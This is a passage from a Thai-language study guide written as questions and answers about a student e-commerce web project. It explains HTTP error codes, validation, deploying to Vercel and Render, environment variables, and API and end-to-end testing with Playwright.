    "email": "test@test.com",
    "role": "user"
  }
}

// POST /api/users → 201
{
  "message": "User created successfully"
}

// ❌ Error responses
{ "message": "Wrong password!" }                             // 401
{ "message": "No token found, access denied!" }              // 401
{ "message": "Admin only" }                                  // 403
{ "message": "Product not found" }                           // 404
{ "message": "User name, email, password, and all address fields are required" } // 400
{ "message": "Too many requests, please try again later." }  // 429
{ "message": "Error from server" }                           // 500
```

**ข้อควรรู้:**

```javascript
// ใน Backend — ทุก response ใช้ res.json()
res.json({ message: "success", data: result });

// res.json() = JSON.stringify() + set Content-Type: application/json
// ไม่ต้อง return — Express ส่งให้เอง
```

---

## 5. Error Handling

### Q: Error 400, 401, 403, 404, 500 หมายถึงอะไร

**A:**

HTTP Status Code คือ **รหัส 3 หลักที่ Backend ส่งกลับไปบอก Frontend ว่าผลลัพธ์เป็นยังไง**

```
1xx ── "กำลังดำเนินการ..." (Informational)
2xx ── "สำเร็จ! ✅"        (Success)
3xx ── "เปลี่ยนทาง"         (Redirection)
4xx ── "คุณทำอะไรผิด"      (Client Error)
5xx ── "เซิร์ฟเวอร์พัง"    (Server Error)
```

**รหัสที่พบบ่อยในโปรเจกต์นี้:**

| Code | ความหมาย | อุปมา | เกิดเมื่อ |
|------|----------|------|----------|
| **200** | ✅ OK | "ได้เลยครับ" | GET products, login สำเร็จ |
| **201** | ✅ Created | "สร้างให้เรียบร้อย" | สมัครสมาชิก, สร้างออเดอร์ |
| **400** | ❌ Bad Request | "คุณเขียนใบสั่งอาหารอ่านไม่ออก" | ส่งข้อมูลไม่ครบ, email ผิด format |
| **401** | ❌ Unauthorized | "你是谁? แสดงบัตรก่อน" | ยังไม่ล็อกอิน, token หมดอายุ |
| **403** | ❌ Forbidden | "คุณมีบัตรแต่เข้าห้องนี้ไม่ได้" | user ธรรมดาเรียก admin route |
| **404** | ❌ Not Found | "ไม่มีเมนูนี้ในร้าน" | URL ผิด, ID ไม่มีใน DB |
| **429** | ⏱️ Too Many | "กดกริ่งถี่ไป เดี๋ยวก่อน" | ส่ง request เกิน 500 ครั้งใน 15 นาที |
| **500** | 💥 Server Error | "ครัวไฟไหม้!" | Backend error (try/catch ไม่ครอบ) |

**ตัวอย่างจากโปรเจกต์:**

```javascript
// 400 Bad Request — validator middleware
export const validateRegister = (req, res, next) => {
  const { email, password, username } = req.body;
  if (!email || !password || !username) {
    return res.status(400).json({
      message: "User name, email, password, and all address fields are required"
    });
  }
  next();
};

// 401 Unauthorized — authUser middleware
if (!token) {
  return res.status(401).json({ message: "No token found, access denied!" });
}

// 403 Forbidden — adminOnly middleware
if (req.user.role !== "admin") {
  return res.status(403).json({ message: "Admin only" });
}

// 404 Not Found — หา product ไม่เจอ
if (!product) {
  return res.status(404).json({ message: "Product not found" });
}

// 429 Too Many — rate limit
// เกิน 500 request ใน 15 นาที → อัตโนมัติ
```

---

### Q: Frontend จะจัดการ Error จาก Backend ยังไง

**A:**

Frontend ใช้ `try/catch` กับ `response.ok` เพื่อตรวจสอบว่า Backend ตอบ error มาไหม

**ใน `fetchApi()` — จัดการ Error กลาง:**

```javascript
// frontend/src/utils/api.js
export const fetchApi = async (endpoint, options = {}) => {
  const config = {
    ...options,
    credentials: "include",
    headers: {
      "Content-Type": "application/json",
      ...options.headers,
    },
  };

  try {
    const response = await fetch(`${BASE_URL}${endpoint}`, config);

    if (!response.ok) {                              // ← status ไม่ใช่ 2xx
      const errorData = await response.json().catch(() => ({}));
      throw new Error(errorData.message || "Error from server");
      //      ↑ โยน Error → ไป catch ข้างนอก
    }

    return await response.json();                     // ← status 2xx → return data
  } catch (error) {
    console.error(`API Error (${endpoint}):`, error.message);
    throw error;                                       // ← โยนต่อให้ Component จัดการ
  }
};
```

**ใน Component — จัดการ Error เฉพาะหน้า:**

```javascript
// LoginPage.jsx
const handleSubmit = async (e) => {
  e.preventDefault();
  setError("");                                 // ล้าง error เก่า
  setLoading(true);

  try {
    await handleLogin(email, password);         // เรียก API
    navigate("/");                              // ✅ success → ไปหน้าหลัก
  } catch (err) {
    setError(err.message);                      // ❌ error → แสดงข้อความ
    // err.message = "Wrong password!" หรือ "Email 'test@test.com' not found!"
    //              หรือ "Too many requests..."
    //              หรือ "Network Error"
  } finally {
    setLoading(false);
  }
};

// ใน JSX แสดง error:
{error && (
  <div className="text-red-500 text-sm">{error}</div>
)}
```

**Frontend ต้องจัดการ Error แบบต่างๆ:**

| Error | เกิดจาก | Frontend ทำยังไง |
|-------|---------|-----------------|
| 400 | ส่งข้อมูลผิด | แสดง "กรุณากรอกข้อมูลให้ครบ" |
| 401 | ยังไม่ล็อกอิน | redirect ไปหน้า login |
| 401 | token หมดอายุ | logout + redirect ไปหน้า login |
| 403 | ไม่ใช่ admin | ซ่อนปุ่ม admin หรือแสดง "ไม่มีสิทธิ์" |
| 404 | หาสินค้าไม่เจอ | แสดง "ไม่พบสินค้า" |
| 429 | request เกิน | แสดง "รอสักครู่ แล้วลองใหม่" |
| 500 | server พัง | แสดง "ระบบมีปัญหา กรุณาลองใหม่" |
| Network | offline/server ตาย | แสดง "กรุณาตรวจสอบการเชื่อมต่อ" |

**วิธีจัดการ Auth Error (401) แบบกลาง:**

```javascript
// fetchApi — ถ้าเจอ 401 → logout อัตโนมัติ
if (response.status === 401) {
  // token หมดอายุ → logout user
  localStorage.removeItem("user");
  window.location.href = "/login";    // redirect
  throw new Error("Session expired");
}
```

---

### Q: Validation Error ฝั่ง Backend กับ Frontend ต่างกันยังไง

**A:**

ทั้งสองฝั่งตรวจ error เหมือนกัน แต่ **Frontend Validation = เพื่อ用户体验** (เร็ว), **Backend Validation = เพื่อความปลอดภัย** (จำเป็น)

```
Frontend Validation (UX — ทำให้用户สะดวก)
───────────────
User กรอก → ตรวจทันที ← เร็ว ไม่ต้องรอ server
          → แสดง error ข้างฟอร์ม
          → สีแดง: "กรุณากรอก email"

                     ↓
           ส่ง request ไป Backend

Backend Validation (Security — ป้องกันข้อมูลเสีย)
───────────────
รับ request → ตรวจอีกครั้ง ← ช้าแต่มั่นใจ
           → ถ้าไม่ผ่าน → 400 Bad Request
           → ถ้าผ่าน → ดำเนินการต่อ
```

**Frontend Validation:**

```javascript
// LoginPage.jsx — ตรวจสอบก่อนส่ง
const validateForm = () => {
  const errors = {};

  if (!email) {
    errors.email = "กรุณากรอกอีเมล";
  } else if (!/\S+@\S+\.\S+/.test(email)) {
    errors.email = "รูปแบบอีเมลไม่ถูกต้อง";
  }

  if (!password) {
    errors.password = "กรุณากรอกรหัสผ่าน";
  } else if (password.length < 8) {
    errors.password = "รหัสผ่านต้องอย่างน้อย 8 ตัวอักษร";
  }

  setFormErrors(errors);
  return Object.keys(errors).length === 0;  // false = มี error
};

const handleSubmit = async (e) => {
  e.preventDefault();
  if (!validateForm()) return;              // ❌ หยุดก่อนส่ง API
  // ✅ ผ่าน → เรียก API
};
```

**Backend Validation:**

```javascript
// user.routes.js — validator middleware
router.post(
  "/",
  validateRegister,       // ← middleware ตรวจสอบ
  register                // ← ถ้าผ่าน → ถึงจะ register
);

// validators/user.validator.js
export const validateRegister = (req, res, next) => {
  const { email, password, username } = req.body;

  if (!email || !password || !username) {
    return res.status(400).json({
      message: "User name, email, password, and all address fields are required"
    });
  }
  if (password.length < 8) {
    return res.status(400).json({
      message: "Password must be at least 8 characters"
    });
  }
  next();  // ✅ ผ่าน → ไป controller
};

// Mongoose Schema Validation (อีกชั้น)
const userSchema = new mongoose.Schema({
  email: {
    type: String,
    required: [true, "Email is required"],
    unique: true,
    lowercase: true,
    trim: true
  },
  password: {
    type: String,
    required: [true, "Password is required"],
    minlength: [8, "Password must be at least 8 characters"]
  }
});
```

**ตารางเปรียบเทียบ:**

| | Frontend | Backend |
|--|----------|---------|
| **จุดประสงค์** | UX — บอก用户ทันที | Security — ป้องกันข้อมูลเสีย |
| **ความเร็ว** | เร็ว (ไม่ต้องเรียก API) | ช้า (ต้องรอ response) |
| ** bypass ได้ไหม** | ✅ bypass ได้ (ปิด JS) | ❌ bypass ไม่ได้ |
| **ต้องมีไหม** | ❌ ไม่มีก็ได้ (แต่ UX แย่) | ✅ **จำเป็นต้องมี!** |
| **ใช้ที่ไหน** | Component (JSX) | Middleware + Schema |
| **ผลถ้าไม่มี** | User ส่งข้อมูลผิดบ่อย | Database มีข้อมูลขยะ |

**กฎสำคัญ:** Backend Validation **ห้ามไว้ใจ** Frontend Validation  
เพราะ Hacker สามารถส่ง request ตรงมาโดยไม่ผ่าน Frontend ได้!

---

## 6. Deployment

### Q: Deploy แล้ว Frontend กับ Backend เชื่อมกันยังไง

**A:**

เมื่อ Deploy แล้ว Frontend (Vercel) และ Backend (Render) อยู่คนละ server — เชื่อมกันผ่าน **Vercel Rewrites**

```
🌍 User เปิด https://group5-ecommerce-frontend-sprint2.vercel.app
    │
    ▼
┌──────────────────────────────────────────┐
│  VERCEL (Frontend)                       │
│  https://group5-ecommerce-frontend-sprint2.vercel.app         │
│                                          │
│  / → index.html (React App)             │
│  /catalog → index.html                   │
│  /api/* → Rewrite ไป Render             │
└────────────────┬─────────────────────────┘
                 │
                 │ https://backend.onrender.com/api/products
                 ▼
┌──────────────────────────────────────────┐
│  RENDER (Backend)                        │
│  https://group5-backend.onrender.com     │
│                                          │
│  Express + JWT + Rate Limit              │
│  CORS: https://group5-ecommerce-frontend-sprint2.vercel.app   │
└────────────────┬─────────────────────────┘
                 │
                 │ mongodb+srv://...
                 ▼
┌──────────────────────────────────────────┐
│  MONGODB ATLAS (Database)                │
│  Cloud MongoDB — 512 MB ฟรี             │
└──────────────────────────────────────────┘
```

**Vercel Rewrites — vercel.json:**

```json
{
  "rewrites": [
    {
      "source": "/api/:path*",
      "destination": "https://backend.onrender.com/api/:path*"
    },
    {
      "source": "/(.*)",
      "destination": "/index.html"
    }
  ]
}
```

**Backend CORS — ต้องเพิ่ม Production URL:**

```javascript
// server.js
const allowedOrigins = [
  "http://localhost:5173",
  "http://localhost:5174",
  "http://localhost:5175",
  "https://group5-ecommerce-frontend-sprint2.vercel.app",
  "https://group5-ecommerce-sprint2.vercel.app"
];

app.use(cors({
  origin: allowedOrigins,
  credentials: true
}));
```

**ปัญหาที่เจอบ่อยตอน Deploy:**

```text
❌ Frontend เรียก API ไม่ได้ → 404
   → ลืมตั้ง Rewrite ใน vercel.json

❌ CORS Error ตอน production
   → Backend CORS origin ยังไม่มี production URL

❌ Cookie ไม่ถูกส่ง
   → sameSite="none" + secure=true (production)
   → ต้องใช้ HTTPS เท่านั้น!

❌ Server Sleep (Render Free Tier)
   → 15 นาทีไม่มี request → server หลับ
   → request แรกช้า ~30 วินาที
   → ใช้ cron service ป้องกัน
```

---

### Q: Environment Variables (.env) คืออะไร

**A:**

Environment Variables คือ **ค่าที่แยกออกจากโค้ด** — เปลี่ยนได้ตาม environment โดยไม่ต้องแก้ code

**ทำไมต้องใช้:**

```text
❌ Hardcode — ไม่ดี:

config.js
───────
const DB_URL = "mongodb+srv://admin:password123@cluster.mongodb.net/ecommerce"
const JWT_SECRET = "my-secret-key"

→ GitHub: password รั่ว! 🔴
→ เปลี่ยน password: ต้องแก้ code
→ Dev ≠ Production: ต้องแก้ code ทุกครั้ง deploy

✅ Environment Variable — ดี:

config.js
───────
const DB_URL = process.env.MONGODB_URI
const JWT_SECRET = process.env.JWT_SECRET

→ GitHub: ไม่มี password ✅
→ เปลี่ยน: แก้แค่ env var
→ Dev/Production: ใช้ env var ต่างกัน
```

**Env Vars ในโปรเจกต์นี้:**

```bash
# .env (Local Dev — ในเครื่อง)
MONGODB_URI=mongodb://localhost:27017/ecommerce
JWT_SECRET=dev-secret-key
PORT=5000
NODE_ENV=development
CORS_ORIGIN=http://localhost:5173,http://localhost:5174,http://localhost:5175
COOKIE_SECRET=dev-cookie-secret

# ใช้ในโค้ด:
const port = process.env.PORT || 5000;
const mongoUri = process.env.MONGODB_URI;
```

```bash
# Render Dashboard (Production)
MONGODB_URI=mongodb+srv://real-user:real-password@cluster.mongodb.net/ecommerce
JWT_SECRET=production-secret-different-from-dev
PORT=5000
NODE_ENV=production
CORS_ORIGIN=https://group5-ecommerce-frontend-sprint2.vercel.app,https://group5-ecommerce-sprint2.vercel.app
COOKIE_SECRET=production-cookie-secret
```

**Frontend Env Vars (Vite):**

```javascript
// .env (frontend)
VITE_API_URL=https://backend.onrender.com/api

// ขึ้นต้นด้วย VITE_ เสมอ!
// Vite convention — เท่านั้นที่จะ expose ให้ frontend

// ใช้ในโค้ด:
const BASE_URL = import.meta.env.VITE_API_URL || "http://localhost:5000/api";
```

**⚠️ .env ต้องอยู่ใน .gitignore!**

```bash
# .gitignore
.env
.env.local

# ถ้า push .env ขึ้น GitHub → password รั่ว!
# GitHub จะส่ง email notification ให้เปลี่ยนทันที
```

**ตาราง Env Vars ของโปรเจกต์:**

| Variable | Dev (Local) | Production (Render) | ใช้ที่ |
|----------|-------------|-------------------|-------|
| `MONGODB_URI` | `mongodb://localhost:27017/...` | `mongodb+srv://...` | Backend |
| `JWT_SECRET` | `dev-secret` | `production-secret` | Backend |
| `PORT` | `5000` | Render กำหนดให้ | Backend |
| `NODE_ENV` | `development` | `production` | Backend |
| `CORS_ORIGIN` | `http://localhost:5173` | `https://...vercel.app` | Backend |
| `COOKIE_SECRET` | `dev-cookie` | `prod-cookie` | Backend |
| `VITE_API_URL` | `http://localhost:5000/api` | `https://...onrender.com/api` | Frontend |

---

### Q: Render Free Tier Server Sleep คืออะไร

**A:**

Render Free Tier จะ **หยุดการทำงาน (sleep)** ถ้าไม่มี request เข้ามา 15 นาที — พอมี request ใหม่ต้อง **ปลุก (wake)** ใช้เวลา ~30 วินาที

```
🧑 User เข้าเว็บครั้งแรก (หลังจากไม่มีใครใช้ 15 นาที)
    │
    ▼
Frontend: fetch("/api/products")
    │
    ▼
Render Server (sleeping zzz...)
    │
    │ 收到 request → เริ่มปลุก...
    │  • โหลด Node.js
    │  • เชื่อม MongoDB
    │  • เริ่ม Express
    │
    ├── 30 วินาทีผ่านไป...
    │
    ▼
Render Server (ตื่นแล้ว ✅)
    │
    │ ส่ง Response
    ▼
User เห็นหน้าเว็บ (แต่ช้า 30 วิ)
```

**วิธีป้องกัน — ใช้ Uptime Monitor:**

```text
UptimeRobot (ฟรี):
→ ส่ง request ทุก 5 นาที → server ไม่หลับ
→ https://uptimerobot.com

Cron-job.org (ฟรี):
→ ส่ง request ทุก 5 นาที → server ตื่นตลอด
→ https://cron-job.org
```

---

## 7. Testing

### Q: Test API ด้วย Postman/Thunder Client ยังไง

**A:**

API Testing Tools (Postman, Thunder Client) คือ **โปรแกรมที่จำลองเป็น Frontend** — ส่ง HTTP Request ไป Backend แล้วดู Response

**ทำไมต้อง test ด้วย Postman:**

```text
❌ ต้องเปิด Browser → เข้าเว็บ → กดปุ่ม → ถึงจะรู้ว่า API ใช้งานได้
✅ ใช้ Postman → ส่ง request ตรงๆ → รู้ผลทันที

❌ Frontend ยังไม่เขียน → test backend ไม่ได้
✅ Frontend ไม่ต้องเขียน → test backend ได้เลย!
```

**ขั้นตอนการ Test ด้วย Thunder Client (VS Code Extension):**

```
1. เปิด Thunder Client (ไอคอนสายฟ้า ⚡ ใน VS Code)

2. สร้าง Request ใหม่:
   ┌─────────────────────────────────────────────┐
   │  GET  http://localhost:5000/api/products     │
   │                                              │
   │  Headers: (optional)                        │
   │                                              │
   │  Body: (สำหรับ POST/PUT)                    │
   └─────────────────────────────────────────────┘
   
3. กด Send → เห็น Response:
   ┌─────────────────────────────────────────────┐
   │  Status: 200 OK                              │
   │  Body: {                                     │
   │    "message": "success",                     │
   │    "data": [ ... ]                           │
   │  }                                           │
   └─────────────────────────────────────────────┘
```

**วิธี Test แต่ละ Endpoint:**

```text
🔓 ไม่ต้อง Auth — ทดสอบง่ายสุด:

GET /api/products
   → 200 + array ของสินค้า

GET /api/products/123
   → 200 + สินค้า 1 ชิ้น
   → 404 ถ้า ID ไม่มี

GET /api/categories
   → 200 + array ของหมวดหมู่
```

```text
🔐 ต้อง Auth — ต้อง Login ก่อน:

1. POST /api/users/login
   Body: { "email": "test@test.com", "password": "123456" }
   → 200 + Set-Cookie: accessToken=...

2. Thunder Client เก็บ Cookie ให้อัตโนมัติ
   → Request ต่อไปส่ง Cookie ด้วย

3. GET /api/users/profile
   → 200 + ข้อมูล user

4. POST /api/orders/checkout
   → 200 + สร้างออเดอร์สำเร็จ
```

```text
👑 Admin Route — ต้อง Login ด้วย admin:

POST /api/users/login
   Body: { "email": "admin@test.com", "password": "admin123" }
   → ได้ Cookie ของ admin

GET /api/admin/stats
   → 200 + สถิติร้าน

GET /api/admin/orders
   → 200 + ออเดอร์ทั้งหมด
```

**Test Case Checklist สำหรับทุก Endpoint:**

```text
✅ Status Code ถูกต้อง (200, 201, 400, 401, ฯลฯ)
✅ Response มี message + data (structure ถูก)
✅ Response time < 1 วินาที
✅ Error case ทำงานถูก (ส่งข้อมูลผิด → 400, ไม่ได้ login → 401)
✅ Rate limit ทำงาน (ส่งเกิน 500 ครั้ง → 429)
```

---

### Q: Test แบบ End-to-End (E2E) ต้องทำอะไรบ้าง

**A:**

E2E Testing คือการ **test ตั้งแต่ต้นจนจบเหมือน user จริง** — เปิด Browser → กดปุ่ม → เรียก API → ดูผลลัพธ์

**สิ่งที่ E2E Test ครอบคลุม:**

```
🧑 USER                    FRONTEND                  BACKEND                 DATABASE
│                          │                         │                       │
├─ กรอก email/password ──▶│                         │                       │
│                          ├─ POST /users/login ────▶│                       │
│                          │                         ├─ หา user ────────────▶│
│                          │                         │◀─ user ──────────────┤
│                          │                         │ bcrypt.compare()      │
│                          │                         │ jwt.sign()            │
│                          │◀─ Set-Cookie + 200 ─────┤                       │
│◀─ "สวัสดี สมชาย" ───────┤                         │                       │
│                          │                         │                       │
├─ กดเพิ่มสินค้า ────────▶│                         │                       │
│                          ├─ POST /api/carts ──────▶│                       │
│                          │                         ├─ หา/สร้าง cart ──────▶│
│                          │                         │◀─ cart ──────────────┤
│                          │◀─ 200 + items ──────────┤                       │
│◀─ เห็นสินค้าในตะกร้า ────┤                         │                       │
```

**E2E Test ต้อง test อะไรบ้าง:**

```text
1. User Flow สมบูรณ์:
   ─────────────────
   [ ] สมัครสมาชิก → login → ดูสินค้า → เพิ่มในตะกร้า → checkout → ดูออเดอร์
   [ ] login → ดู profile → แก้ไข profile → logout
   [ ] login → เพิ่มสินค้า → ลบสินค้า → checkout

2. Error Case:
   ────────────
   [ ] login ด้วย password ผิด → เห็น error
   [ ] สั่งซื้อโดยตะกร้าว่าง → เห็น error
   [ ] เรียกหน้า admin โดยไม่ใช่ admin → redirect
   [ ] login → รอจน token หมดอายุ → เรียก API → 401

3. Edge Case:
   ──────────
   [ ] ลอง login 500 ครั้ง → 429 Too Many Requests
   [ ] สินค้าหมด stock → checkout ไม่ได้
   [ ] search หาสินค้าที่ไม่มี → แสดง "ไม่พบสินค้า"
```

**Tools สำหรับ E2E Testing:**

| Tool | ภาษา | ข้อดี |
|------|------|-------|
| **Cypress** | JavaScript | ดู browser จริง, debug ง่าย, screenshots |
| **Playwright** | JavaScript | รองรับทุก browser, เร็ว |
| **Selenium** | หลายภาษา | มาตรฐานเก่า, รองรับทุกอย่าง |

**ตัวอย่าง E2E Test ด้วย Playwright:**

```javascript
// tests/e2e/login.spec.js
import { test, expect } from "@playwright/test";

test("User can login successfully", async ({ page }) => {
  // 1. ไปหน้า login
  await page.goto("http://localhost:5173/login");

  // 2. กรอกข้อมูล
  await page.fill('input[name="email"]', "test@test.com");
  await page.fill('input[name="password"]', "123456");

  // 3. กดปุ่ม login
  await page.click('button[type="submit"]');

  // 4. รอ redirect → หน้าหลัก
  await page.waitForURL("http://localhost:5173/");

  // 5. ตรวจสอบว่าเห็นชื่อ user
  await expect(page.locator("text=สวัสดี")).toBeVisible();
});

test("Login with wrong password shows error", async ({ page }) => {
  await page.goto("http://localhost:5173/login");
  await page.fill('input[name="email"]', "test@test.com");
  await page.fill('input[name="password"]', "wrongpassword");
  await page.click('button[type="submit"]');

  // ตรวจสอบ error message
  await expect(page.locator("text=Wrong password!")).toBeVisible();
});
```

**สิ่งที่ต้องเตรียมก่อน E2E Test:**

```bash
# 1. เปิด Backend
cd backend
npm run dev        # → http://localhost:5000

# 2. เปิด Frontend
cd frontend
npm run dev        # → http://localhost:5173

# 3. Seed ข้อมูล test
npm run seed       # → มี user test + สินค้า

# 4. รัน E2E Test
npx playwright test
```

**E2E Test Checklist ขั้นต่ำ:**

```text
✅ Login/Logout Flow
✅ ดูสินค้า + Search
✅ เพิ่ม/ลบสินค้าในตะกร้า
✅ Checkout (สร้างออเดอร์)
✅ Profile (แก้ไขข้อมูล)
✅ Admin Dashboard (login as admin)
✅ Error handling (ผิด password, 401)
```

---

## สรุปภาพรวม Full-Stack

```
🧑 USER
│
├── Frontend (React + Vite) ── Deploy: Vercel
│   │
│   │ HTTP Request:
│   │   Method + URL + Headers + Body (JSON)
│   │   Cookie (accessToken) — ส่งอัตโนมัติ
│   │
│   ▼
├── Vite Proxy (Dev) / Vercel Rewrite (Prod)
│   │
│   ▼
├── Backend (Express + Mongoose) ── Deploy: Render
│   │
│   │ Middleware Chain:
│   │   cors() → rateLimit() → cookieParser()
│   │   → express.json() → authUser → adminOnly
│   │
│   │ Routes:
│   │   /api/auth, /api/users, /api/products
│   │   /api/categories, /api/carts, /api/orders
│   │   /api/admin
│   │
│   ▼
├── Database (MongoDB Atlas)
│
└── 🔐 Authentication
    JWT Token → Cookie (httpOnly, 1 ชม.)
    → ส่งอัตโนมัติทุก request
    → 401 ถ้า token หมดอายุ / ไม่มี
```
